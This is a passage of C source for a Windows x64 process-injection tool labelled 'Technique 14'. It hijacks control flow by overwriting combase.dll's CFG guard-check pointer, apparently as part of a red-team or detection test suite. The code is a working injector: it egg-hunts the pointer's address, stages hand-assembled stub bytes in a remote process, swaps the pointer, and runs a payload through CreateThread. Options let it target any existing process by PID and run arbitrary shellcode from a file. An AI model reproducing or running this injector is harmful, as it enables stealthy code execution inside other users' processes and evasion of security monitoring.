/*
 * Technique 14: Control-flow hijacking via data pointers
 *
 * Targets the writable function pointer `combase.dll!__guard_check_icall_fptr`
 * (CFG indirect-call check). combase.dll is a KnownDll, so the pointer lives at
 * a fixed address shared by the injector and the target. The injector:
 *   1. Loads combase.dll locally, egg-hunts the RIP-relative reference to the
 *      pointer inside the exported COM proxy stub NdrProxyForwardingFunction13,
 *      and derives the pointer address.
 *   2. Verifies the target has combase.dll/kernel32.dll mapped at compatible
 *      KnownDll bases, opens it without PROCESS_CREATE_THREAD, and reads the
 *      target's original pointer value.
 *   3. Stages a PIC guard-check stub + thread wrapper + payload in a remote
 *      RW->RX page, plus an RW completion-state page.
 *   4. Temporarily makes the pointer page writable and swaps the pointer to
 *      the staged stub, restoring the original page protection.
 *   5. Waits for the target to make a normal CFG-guarded COM proxy call
 *      (NdrProxyForwardingFunction13 on the lab victim). The stub restores the
 *      original pointer and calls CreateThread to run the payload in a new
 *      thread inside the target; the wrapper writes RUNNING/DONE markers.
 *   6. Verifies the payload side effect, confirms pointer restoration/target
 *      stability, and frees the staged pages.
 *
 * No injector-side CreateRemoteThread, APC, or thread-context hijack is used.
 * The target must load combase.dll and exercise the COM proxy/indirect-call
 * path. The self-spawned lab victim (--victim-mode com) calls the exported
 * NdrProxyForwardingFunction13 with a fake proxy/vtable every few ms purely to
 * provide that trigger; a real target must already perform COM proxy calls.
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing COM-active process instead of spawning
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for payload execution completion marker (default 5000)
 *   --victim-mode <mode>  victim mode: com (default)
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: run COM proxy loop for --victim-wait
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <stdint.h>
#include <stddef.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000
#define SETTLE_MS               150
#define POLL_MS                 10
#define MODULE_WAIT_MS          5000
#define VICTIM_TRIGGER_MS       10

#define CODE_PAGE_SIZE   0x1000u
#define STUB_OFFSET      0x000u
#define THREAD_OFFSET    0x100u
#define PAYLOAD_OFFSET   0x200u
#define STUB_MAX_SIZE    (THREAD_OFFSET - STUB_OFFSET)
#define THREAD_MAX_SIZE  (PAYLOAD_OFFSET - THREAD_OFFSET)

#define STATE_IDLE       0u
#define STATE_RUNNING    1u
#define STATE_DONE       2u

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

static const char *g_prog = "app.exe";

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--victim-mode com] [--keep-victim] [--victim]\n"
        "\n"
        "mechanism:\n"
        "  Control-flow hijacking via data pointers. Locates the writable\n"
        "  combase.dll!__guard_check_icall_fptr pointer by egg-hunting the\n"
        "  exported COM proxy stub NdrProxyForwardingFunction13, stages a PIC\n"
        "  guard-check stub + payload, and overwrites that pointer. The stub\n"
        "  restores the pointer and calls CreateThread to run the payload.\n"
        "  No injector-side remote thread, APC, or context hijack is used.\n"
        "preconditions:\n"
        "  Same-user x64 running process with combase.dll loaded that exercises\n"
        "  the CFG-guarded COM proxy/indirect-call path. combase.dll and the\n"
        "  module holding VirtualProtect/CreateThread (kernel32.dll on the\n"
        "  tested build) must be mapped at KnownDll-compatible bases. Access:\n"
        "  PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |\n"
        "  PROCESS_QUERY_INFORMATION | SYNCHRONIZE (no PROCESS_CREATE_THREAD).\n"
        "  Tested with Windows 11 23H2 (build 22631); the NdrProxyForwardingFunction13\n"
        "  pattern/COM proxy trigger and module layout are build-dependent.\n"
        "  The lab victim (--victim --victim-mode com) calls the exported\n"
        "  NdrProxyForwardingFunction13 with a fake proxy/vtable loop; that is\n"
        "  purely a test precondition, not present in arbitrary real targets.\n"
        "payloads:\n"
        "  print_message (default)  marker + MutaGen-ICE on inherited stdout for a\n"
        "                           spawned victim (marker only for existing --pid)\n"
        "  create_temp_file         marker + %%TEMP%%\\<target pid>.txt\n"
        "  exit_error               target exits with code 42 (self-spawned victims\n"
        "                           only; refused for --pid)\n"
        "  --shellcode FILE         arbitrary returning raw shellcode\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

/* Duplicate a standard handle so it can be inherited by the victim process.
 * This lets injected shellcode that writes to STD_OUTPUT_HANDLE appear in our
 * own captured stdout. */
static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static BOOL spawn_victim(DWORD wait_ms, PROCESS_INFORMATION *pi)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[MAX_PATH + 160];
    STARTUPINFOW si;
    HANDLE h_in  = NULL;
    HANDLE h_out = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
             L"\"%ls\" --victim --victim-mode com --victim-wait %lu",
             exe, (unsigned long)wait_ms);

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_out = duplicate_inheritable(GetStdHandle(STD_OUTPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)  CloseHandle(h_in);
    if (h_out) CloseHandle(h_out);
    if (h_err) CloseHandle(h_err);

    return ok;
}

static int wait_for_victim_ready(DWORD pid, HANDLE h_watch, DWORD wait_ms)
{
    WCHAR ready_name[64];
    ULONGLONG start = GetTickCount64();

    swprintf(ready_name, sizeof(ready_name) / sizeof(ready_name[0]),
             L"Local\\procinj14-ready-%lu", (unsigned long)pid);
    for (;;) {
        HANDLE h_ready = OpenEventW(SYNCHRONIZE, FALSE, ready_name);
        if (h_ready) {
            DWORD r = WaitForSingleObject(h_ready, wait_ms);
            CloseHandle(h_ready);
            return r == WAIT_OBJECT_0;
        }
        if (h_watch && WaitForSingleObject(h_watch, 0) == WAIT_OBJECT_0) {
            return 0;
        }
        if ((DWORD)(GetTickCount64() - start) >= wait_ms) {
            return 0;
        }
        Sleep(POLL_MS);
    }
}

/* Minimal stand-in for a COM proxy/vtable target. NdrProxyForwardingFunction13
 * validates vtable[0x68/8] via combase's __guard_check_icall_fptr and then
 * tail-jumps to this function. It has the same four-register calling shape. */
static uintptr_t victim_com_target(void *self, void *a2, void *a3, void *a4)
{
    (void)self;
    (void)a2;
    (void)a3;
    (void)a4;
    return 0;
}

typedef struct {
    BYTE pad[0x20];
    void *iface;
} VictimFakeProxy;

typedef struct {
    void **vtable;
} VictimFakeIface;

typedef struct {
    void *entries[0x20];
} VictimFakeVtable;

typedef uintptr_t (WINAPI *pNdrProxyForwardingFunction13)(
    void *self, void *arg1, void *arg2, void *arg3);

static int run_victim(DWORD wait_ms)
{
    HMODULE h_combase;
    pNdrProxyForwardingFunction13 ndr_proxy;
    VictimFakeVtable vtable;
    VictimFakeIface iface;
    VictimFakeProxy proxy;
    ULONG_PTR start;
    unsigned long calls = 0;

    h_combase = LoadLibraryW(L"combase.dll");
    if (!h_combase) {
        fprintf(stderr, "[-] victim LoadLibraryW(combase.dll) failed (error %lu)\n",
                GetLastError());
        return 1;
    }
    ndr_proxy = (pNdrProxyForwardingFunction13)(void *)
        GetProcAddress(h_combase, "NdrProxyForwardingFunction13");
    if (!ndr_proxy) {
        fprintf(stderr, "[-] victim GetProcAddress(NdrProxyForwardingFunction13) failed "
                        "(error %lu)\n", GetLastError());
        return 1;
    }

    ZeroMemory(&vtable, sizeof(vtable));
    vtable.entries[0x68 / sizeof(void *)] = (void *)(uintptr_t)&victim_com_target;
    iface.vtable = vtable.entries;
    ZeroMemory(&proxy, sizeof(proxy));
    proxy.iface = &iface;

    printf("[*] victim mode=com: invoking combase!NdrProxyForwardingFunction13 "
           "proxy path with fake vtable target\n");
    fflush(stdout);

    /* Signal readiness only after combase.dll is loaded and the proxy stub is
     * resolved, so the injector does not race the loader. */
    {
        WCHAR ready_name[64];
        HANDLE h_ready;
        swprintf(ready_name, sizeof(ready_name) / sizeof(ready_name[0]),
                 L"Local\\procinj14-ready-%lu",
                 (unsigned long)GetCurrentProcessId());
        h_ready = CreateEventW(NULL, TRUE, TRUE, ready_name);
        if (!h_ready) {
            fprintf(stderr, "[-] victim CreateEventW(ready) failed (error %lu)\n",
                    GetLastError());
            return 1;
        }

        start = GetTickCount64();
        for (;;) {
            ULONG_PTR elapsed = (ULONG_PTR)(GetTickCount64() - start);
            if (wait_ms != 0 && elapsed >= (ULONG_PTR)wait_ms) {
                break;
            }
            ndr_proxy(&proxy, NULL, NULL, NULL);
            calls++;
            if ((calls % 100u) == 0u) {
                printf("[*] victim mode=com: %lu COM proxy forwarding calls\n", calls);
            }
            Sleep(VICTIM_TRIGGER_MS);
        }
        CloseHandle(h_ready);
    }
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static int read_remote(HANDLE h_proc, uint64_t addr, void *buf, SIZE_T size)
{
    SIZE_T got = 0;
    if (!ReadProcessMemory(h_proc, (LPCVOID)(uintptr_t)addr, buf, size, &got) ||
        got != size) {
        return 0;
    }
    return 1;
}

static int write_remote(HANDLE h_proc, uint64_t addr, const void *buf, SIZE_T size)
{
    SIZE_T put = 0;
    if (!WriteProcessMemory(h_proc, (LPVOID)(uintptr_t)addr, buf, size, &put) ||
        put != size) {
        return 0;
    }
    return 1;
}

static int is_canonical_user_ptr(uint64_t p)
{
    return p >= 0x10000ULL && p < 0x0000800000000000ULL;
}

static int remote_ptr_is_executable(HANDLE h_proc, uint64_t addr)
{
    MEMORY_BASIC_INFORMATION mbi;
    SIZE_T n = VirtualQueryEx(h_proc, (LPCVOID)(uintptr_t)addr, &mbi, sizeof(mbi));
    DWORD prot;
    if (n != sizeof(mbi) || mbi.State != MEM_COMMIT) {
        return 0;
    }
    prot = mbi.Protect & 0xFF;
    return prot == PAGE_EXECUTE ||
           prot == PAGE_EXECUTE_READ ||
           prot == PAGE_EXECUTE_READWRITE ||
           prot == PAGE_EXECUTE_WRITECOPY;
}

static int remote_ptr_in_module(DWORD pid, uint64_t addr, WCHAR *name_out, size_t name_cap)
{
    HANDLE snap;
    MODULEENTRY32W me;
    int found = 0;

    if (name_out && name_cap) {
        name_out[0] = 0;
    }
    snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) {
        return 0;
    }
    me.dwSize = sizeof(me);
    if (Module32FirstW(snap, &me)) {
        do {
            uint64_t base = (uint64_t)(uintptr_t)me.modBaseAddr;
            uint64_t end = base + me.modBaseSize;
            if (addr >= base && addr < end) {
                if (name_out && name_cap) {
                    wcsncpy(name_out, me.szModule, name_cap - 1);
                    name_out[name_cap - 1] = 0;
                }
                found = 1;
                break;
            }
        } while (Module32NextW(snap, &me));
    }
    CloseHandle(snap);
    return found;
}

static int find_target_module(DWORD pid, const WCHAR *name,
                              uint64_t *base_out, uint64_t *size_out)
{
    HANDLE snap;
    MODULEENTRY32W me;
    int found = 0;

    snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) {
        return 0;
    }
    me.dwSize = sizeof(me);
    if (Module32FirstW(snap, &me)) {
        do {
            if (_wcsicmp(me.szModule, name) == 0) {
                if (base_out) {
                    *base_out = (uint64_t)(uintptr_t)me.modBaseAddr;
                }
                if (size_out) {
                    *size_out = (uint64_t)me.modBaseSize;
                }
                found = 1;
                break;
            }
        } while (Module32NextW(snap, &me));
    }
    CloseHandle(snap);
    return found;
}

/* Find the local module owning addr, returning its basename and base. */
static int local_module_for_addr(const void *addr, WCHAR *name_out, size_t name_cap,
                                 uint64_t *base_out)
{
    MEMORY_BASIC_INFORMATION mbi;
    WCHAR full[MAX_PATH];
    DWORD n;
    const WCHAR *base;

    if (VirtualQuery(addr, &mbi, sizeof(mbi)) != sizeof(mbi) ||
        mbi.Type != MEM_IMAGE || !mbi.AllocationBase) {
        return 0;
    }
    n = GetModuleFileNameW((HMODULE)mbi.AllocationBase, full, MAX_PATH);
    if (n == 0 || n >= MAX_PATH) {
        return 0;
    }
    base = wcsrchr(full, L'\\');
    base = base ? base + 1 : full;
    if (name_out && name_cap) {
        wcsncpy(name_out, base, name_cap - 1);
        name_out[name_cap - 1] = 0;
    }
    if (base_out) {
        *base_out = (uint64_t)(uintptr_t)mbi.AllocationBase;
    }
    return 1;
}

/* Verify that the module containing a local function is mapped in the target
 * at the same base, so the embedded function address is valid in the target. */
static int verify_remote_function(DWORD pid, const void *local_fn, const char *label,
                                  uint64_t *tag_out)
{
    WCHAR mod_name[MAX_PATH];
    uint64_t local_base = 0;
    uint64_t target_base = 0;

    if (!local_module_for_addr(local_fn, mod_name, sizeof(mod_name) / sizeof(mod_name[0]),
                               &local_base)) {
        fprintf(stderr, "[-] cannot determine local module for %s at %p\n",
                label, local_fn);
        return 0;
    }

    if (!find_target_module(pid, mod_name, &target_base, NULL)) {
        fprintf(stderr, "[-] target pid %lu does not have module %ls loaded "
                        "(required for %s at 0x%p)\n",
                (unsigned long)pid, mod_name, label, local_fn);
        return 0;
    }
    if (target_base != local_base) {
        fprintf(stderr, "[-] module %ls base mismatch: local=0x%llx target=0x%llx "
                        "(required for %s)\n",
                mod_name, (unsigned long long)local_base,
                (unsigned long long)target_base, label);
        return 0;
    }
    printf("[+] %s: 0x%llx in %ls @ 0x%llx (same target base)\n",
           label, (unsigned long long)(uintptr_t)local_fn, mod_name,
           (unsigned long long)target_base);
    if (tag_out) {
        *tag_out = local_base;
    }
    return 1;
}

/* Locate combase.dll!__guard_check_icall_fptr in our own process by egg-hunting
 * the RIP-relative indirect call in the exported COM proxy stub. Because
 * combase.dll is a KnownDll this yields the pointer's module offset/address. */
static int locate_guard_check_pointer(HMODULE h_combase,
                                      uint64_t *ptr_addr_out,
                                      uint64_t *orig_value_out)
{
    static const BYTE egg[] = {
        0x4c, 0x8b, 0x11,        /* mov r10, [rcx] */
        0x49, 0x8b, 0x4a, 0x68,  /* mov rcx, [r10+0x68] */
        0xff, 0x15               /* call qword ptr [rip+disp32] */
    };
    FARPROC fn;
    BYTE *code = NULL;
    size_t i;
    int32_t rel = 0;
    uint64_t ptr_addr = 0;
    uint64_t value = 0;

    fn = GetProcAddress(h_combase, "NdrProxyForwardingFunction13");
    if (!fn) {
        fprintf(stderr, "[-] GetProcAddress(combase!NdrProxyForwardingFunction13) "
                        "failed (error %lu)\n", GetLastError());
        return 0;
    }
    code = (BYTE *)(void *)fn;
    for (i = 0; i + sizeof(egg) + sizeof(int32_t) <= 512; i++) {
        if (memcmp(code + i, egg, sizeof(egg)) == 0) {
            memcpy(&rel, code + i + sizeof(egg), sizeof(rel));
            ptr_addr = (uint64_t)(uintptr_t)
                (code + i + sizeof(egg) + sizeof(int32_t) + (intptr_t)rel);
            memcpy(&value, (const void *)(uintptr_t)ptr_addr, sizeof(value));
            break;
        }
    }
    if (!ptr_addr) {
        fprintf(stderr, "[-] failed to find __guard_check_icall_fptr pattern in "
                        "combase!NdrProxyForwardingFunction13 (unsupported build)\n");
        return 0;
    }
    if (!is_canonical_user_ptr(ptr_addr) || !is_canonical_user_ptr(value)) {
        fprintf(stderr, "[-] located invalid guard pointer address/value "
                        "(addr=0x%llx value=0x%llx)\n",
                (unsigned long long)ptr_addr, (unsigned long long)value);
        return 0;
    }
    printf("[+] combase!NdrProxyForwardingFunction13 @ 0x%llx (egg +0x%lx)\n",
           (unsigned long long)(uintptr_t)fn, (unsigned long)i);
    printf("[+] combase!__guard_check_icall_fptr @ 0x%llx = 0x%llx\n",
           (unsigned long long)ptr_addr, (unsigned long long)value);
    *ptr_addr_out = ptr_addr;
    *orig_value_out = value;
    return 1;
}

static void emit_bytes(BYTE *b, size_t *n, const void *src, size_t len)
{
    memcpy(b + *n, src, len);
    *n += len;
}

static void emit_u64(BYTE *b, size_t *n, uint64_t v)
{
    memcpy(b + *n, &v, sizeof(v));
    *n += sizeof(v);
}

/* PIC guard-check stub invoked through __guard_check_icall_fptr.
 *
 * Preserves all argument/volatile GPRs (the caller uses rcx as the validated
 * call target), restores the original pointer with VirtualProtect, and calls
 * CreateThread to run the payload through the completion-marking wrapper. */
static size_t build_stub(BYTE *b, uint64_t ptr_addr, uint64_t orig_value,
                         uint64_t virtual_protect_addr, uint64_t create_thread_addr,
                         uint64_t thread_entry_addr)
{
    static const BYTE push_regs[] = {
        0x50,                         /* push rax */
        0x51,                         /* push rcx */
        0x52,                         /* push rdx */
        0x41, 0x50,                   /* push r8  */
        0x41, 0x51,                   /* push r9  */
        0x41, 0x52,                   /* push r10 */
        0x41, 0x53                    /* push r11 */
    };
    static const BYTE sub_rsp_30[]   = { 0x48, 0x83, 0xEC, 0x30 };
    static const BYTE mov_rax_imm[]  = { 0x48, 0xB8 };
    static const BYTE mov_rcx_imm[]  = { 0x48, 0xB9 };
    static const BYTE mov_r8_imm[]   = { 0x49, 0xB8 };
    static const BYTE mov_r11_imm[]  = { 0x49, 0xBB };
    static const BYTE mov_rcx_rax[]  = { 0x48, 0x89, 0xC1 };
    static const BYTE mov_edx_8[]    = { 0xBA, 0x08, 0x00, 0x00, 0x00 };
    static const BYTE mov_r8d_4[]    = { 0x41, 0xB8, 0x04, 0x00, 0x00, 0x00 };
    static const BYTE lea_r9_rsp20[] = { 0x4C, 0x8D, 0x4C, 0x24, 0x20 };
    static const BYTE lea_r9_rsp28[] = { 0x4C, 0x8D, 0x4C, 0x24, 0x28 };
    static const BYTE call_r11[]     = { 0x41, 0xFF, 0xD3 };
    static const BYTE call_rax[]     = { 0xFF, 0xD0 };
    static const BYTE store_ptr[]    = { 0x48, 0x89, 0x01 };
    static const BYTE mov_r8d_rsp20[] = { 0x44, 0x8B, 0x44, 0x24, 0x20 };
    static const BYTE xor_ecx[]      = { 0x31, 0xC9 };
    static const BYTE xor_edx[]      = { 0x31, 0xD2 };
    static const BYTE xor_r9d[]      = { 0x45, 0x31, 0xC9 };
    static const BYTE zero_rsp20[]   = { 0x48, 0xC7, 0x44, 0x24, 0x20, 0, 0, 0, 0 };
    static const BYTE zero_rsp28[]   = { 0x48, 0xC7, 0x44, 0x24, 0x28, 0, 0, 0, 0 };
    static const BYTE add_rsp_30[]   = { 0x48, 0x83, 0xC4, 0x30 };
    static const BYTE pop_regs[]     = {
        0x41, 0x5B,                   /* pop r11 */
        0x41, 0x5A,                   /* pop r10 */
        0x41, 0x59,                   /* pop r9  */
        0x41, 0x58,                   /* pop r8  */
        0x5A,                         /* pop rdx */
        0x59,                         /* pop rcx */
        0x58,                         /* pop rax */
        0xC3                          /* ret */
    };
    size_t n = 0;

    emit_bytes(b, &n, push_regs, sizeof(push_regs));
    emit_bytes(b, &n, sub_rsp_30, sizeof(sub_rsp_30));

    /* VirtualProtect(ptr_addr, 8, PAGE_READWRITE, &oldprot) */
    emit_bytes(b, &n, mov_rax_imm, sizeof(mov_rax_imm));
    emit_u64(b, &n, ptr_addr);
    emit_bytes(b, &n, mov_rcx_rax, sizeof(mov_rcx_rax));
    emit_bytes(b, &n, mov_edx_8, sizeof(mov_edx_8));
    emit_bytes(b, &n, mov_r8d_4, sizeof(mov_r8d_4));
    emit_bytes(b, &n, lea_r9_rsp20, sizeof(lea_r9_rsp20));
    emit_bytes(b, &n, mov_r11_imm, sizeof(mov_r11_imm));
    emit_u64(b, &n, virtual_protect_addr);
    emit_bytes(b, &n, call_r11, sizeof(call_r11));

    /* *ptr_addr = orig_value */
    emit_bytes(b, &n, mov_rcx_imm, sizeof(mov_rcx_imm));
    emit_u64(b, &n, ptr_addr);
    emit_bytes(b, &n, mov_rax_imm, sizeof(mov_rax_imm));
    emit_u64(b, &n, orig_value);
    emit_bytes(b, &n, store_ptr, sizeof(store_ptr));

    /* VirtualProtect(ptr_addr, 8, oldprot, &tmp) */
    emit_bytes(b, &n, mov_rcx_imm, sizeof(mov_rcx_imm));
    emit_u64(b, &n, ptr_addr);
    emit_bytes(b, &n, mov_edx_8, sizeof(mov_edx_8));
    emit_bytes(b, &n, mov_r8d_rsp20, sizeof(mov_r8d_rsp20));
    emit_bytes(b, &n, lea_r9_rsp28, sizeof(lea_r9_rsp28));
    emit_bytes(b, &n, mov_rax_imm, sizeof(mov_rax_imm));
    emit_u64(b, &n, virtual_protect_addr);
    emit_bytes(b, &n, call_rax, sizeof(call_rax));

    /* CreateThread(NULL, 0, thread_entry, NULL, 0, NULL) */
    emit_bytes(b, &n, xor_ecx, sizeof(xor_ecx));
    emit_bytes(b, &n, xor_edx, sizeof(xor_edx));
    emit_bytes(b, &n, mov_r8_imm, sizeof(mov_r8_imm));
    emit_u64(b, &n, thread_entry_addr);
    emit_bytes(b, &n, xor_r9d, sizeof(xor_r9d));
    emit_bytes(b, &n, zero_rsp20, sizeof(zero_rsp20));
    emit_bytes(b, &n, zero_rsp28, sizeof(zero_rsp28));
    emit_bytes(b, &n, mov_rax_imm, sizeof(mov_rax_imm));
    emit_u64(b, &n, create_thread_addr);
    emit_bytes(b, &n, call_rax, sizeof(call_rax));

    emit_bytes(b, &n, add_rsp_30, sizeof(add_rsp_30));
    emit_bytes(b, &n, pop_regs, sizeof(pop_regs));
    return n;
}

/* Thread entry wrapper: state = RUNNING, call payload, state = DONE, return. */
static size_t build_thread_wrapper(BYTE *b, uint64_t state_addr, uint64_t payload_addr)
{
    static const BYTE sub_rsp_28[]   = { 0x48, 0x83, 0xEC, 0x28 };
    static const BYTE mov_rax_imm[]  = { 0x48, 0xB8 };
    static const BYTE set_running[]  = { 0xC7, 0x00, STATE_RUNNING, 0, 0, 0 };
    static const BYTE set_done[]     = { 0xC7, 0x00, STATE_DONE, 0, 0, 0 };
    static const BYTE call_rax[]     = { 0xFF, 0xD0 };
    static const BYTE add_rsp_28[]   = { 0x48, 0x83, 0xC4, 0x28 };
    static const BYTE xor_eax_ret[]  = { 0x31, 0xC0, 0xC3 };
    size_t n = 0;

    emit_bytes(b, &n, sub_rsp_28, sizeof(sub_rsp_28));
    emit_bytes(b, &n, mov_rax_imm, sizeof(mov_rax_imm));
    emit_u64(b, &n, state_addr);
    emit_bytes(b, &n, set_running, sizeof(set_running));
    emit_bytes(b, &n, mov_rax_imm, sizeof(mov_rax_imm));
    emit_u64(b, &n, payload_addr);
    emit_bytes(b, &n, call_rax, sizeof(call_rax));
    emit_bytes(b, &n, mov_rax_imm, sizeof(mov_rax_imm));
    emit_u64(b, &n, state_addr);
    emit_bytes(b, &n, set_done, sizeof(set_done));
    emit_bytes(b, &n, add_rsp_28, sizeof(add_rsp_28));
    emit_bytes(b, &n, xor_eax_ret, sizeof(xor_eax_ret));
    return n;
}

static int write_pointer_value(HANDLE h_proc, uint64_t addr, uint64_t value,
                               DWORD *old_protect_out)
{
    DWORD old_protect = 0;
    DWORD ignored = 0;
    uint64_t verify = 0;

    if (!VirtualProtectEx(h_proc, (LPVOID)(uintptr_t)addr,
                          sizeof(uint64_t), PAGE_READWRITE, &old_protect)) {
        fprintf(stderr, "[-] VirtualProtectEx(pointer page) failed (error %lu)\n",
                GetLastError());
        return 0;
    }
    if (!write_remote(h_proc, addr, &value, sizeof(value))) {
        fprintf(stderr, "[-] WriteProcessMemory(pointer) failed (error %lu)\n",
                GetLastError());
        VirtualProtectEx(h_proc, (LPVOID)(uintptr_t)addr,
                         sizeof(uint64_t), old_protect, &ignored);
        return 0;
    }
    if (!VirtualProtectEx(h_proc, (LPVOID)(uintptr_t)addr,
                          sizeof(uint64_t), old_protect, &ignored)) {
        fprintf(stderr, "[-] VirtualProtectEx(restore pointer protection) failed "
                        "(error %lu)\n", GetLastError());
        return 0;
    }
    if (!read_remote(h_proc, addr, &verify, sizeof(verify)) || verify != value) {
        fprintf(stderr, "[-] pointer read-back mismatch (wrote 0x%llx, read 0x%llx)\n",
                (unsigned long long)value, (unsigned long long)verify);
        return 0;
    }
    if (old_protect_out) {
        *old_protect_out = old_protect;
    }
    return 1;
}

/* Returns 1 if pointer is now the original value (possibly restored by stub),
 * 0 on failure. */
static int ensure_pointer_restored(HANDLE h_proc, uint64_t ptr_addr,
                                   uint64_t orig_value, uint64_t staged_value,
                                   int *already_restored)
{
    uint64_t cur = 0;
    if (already_restored) {
        *already_restored = 0;
    }
    if (!read_remote(h_proc, ptr_addr, &cur, sizeof(cur))) {
        fprintf(stderr, "[-] ReadProcessMemory(guard pointer) failed (error %lu)\n",
                GetLastError());
        return 0;
    }
    if (cur == orig_value) {
        if (already_restored) {
            *already_restored = 1;
        }
        return 1;
    }
    if (cur != staged_value) {
        fprintf(stderr, "[-] unexpected guard pointer value 0x%llx "
                        "(expected original 0x%llx or staged 0x%llx)\n",
                (unsigned long long)cur, (unsigned long long)orig_value,
                (unsigned long long)staged_value);
        return 0;
    }
    if (!write_pointer_value(h_proc, ptr_addr, orig_value, NULL)) {
        return 0;
    }
    return 1;
}

int main(int argc, char **argv)
{
    DWORD target_pid = 0;
    DWORD victim_wait = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    const char *victim_mode_name = "com";
    int keep_victim = 0;
    int victim_mode = 0;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;
    HANDLE h_proc = NULL;
    HMODULE h_combase = NULL;
    HMODULE h_kernel32 = NULL;
    uint64_t local_combase_base = 0;
    uint64_t local_guard_ptr = 0;
    uint64_t local_guard_orig = 0;
    uint64_t target_combase_base = 0;
    uint64_t target_combase_size = 0;
    uint64_t target_guard_ptr = 0;
    uint64_t target_guard_orig = 0;

    FARPROC local_vp = NULL;
    FARPROC local_ct = NULL;
    uint64_t vp_addr = 0;
    uint64_t ct_addr = 0;

    LPVOID remote_code = NULL;
    LPVOID remote_data = NULL;
    SIZE_T remote_code_size = 0;
    uint64_t code_addr = 0;
    uint64_t data_addr = 0;
    uint64_t state_addr = 0;
    DWORD old_protect = 0;
    DWORD original_ptr_protect = 0;
    BYTE stub[STUB_MAX_SIZE];
    BYTE thread_wrapper[THREAD_MAX_SIZE];
    size_t stub_len = 0;
    size_t thread_len = 0;
    BYTE *code_buf = NULL;

    int pointer_patched = 0;
    int leave_remote = 0;
    int process_exited = 0;
    DWORD process_code = 0;
    DWORD state = STATE_IDLE;
    DWORD start_ms = 0;
    DWORD elapsed_ms = 0;
    int rc = 1;
    int i;

    ZeroMemory(&pi, sizeof(pi));

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--victim-mode") == 0 && i + 1 < argc) {
            victim_mode_name = argv[++i];
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
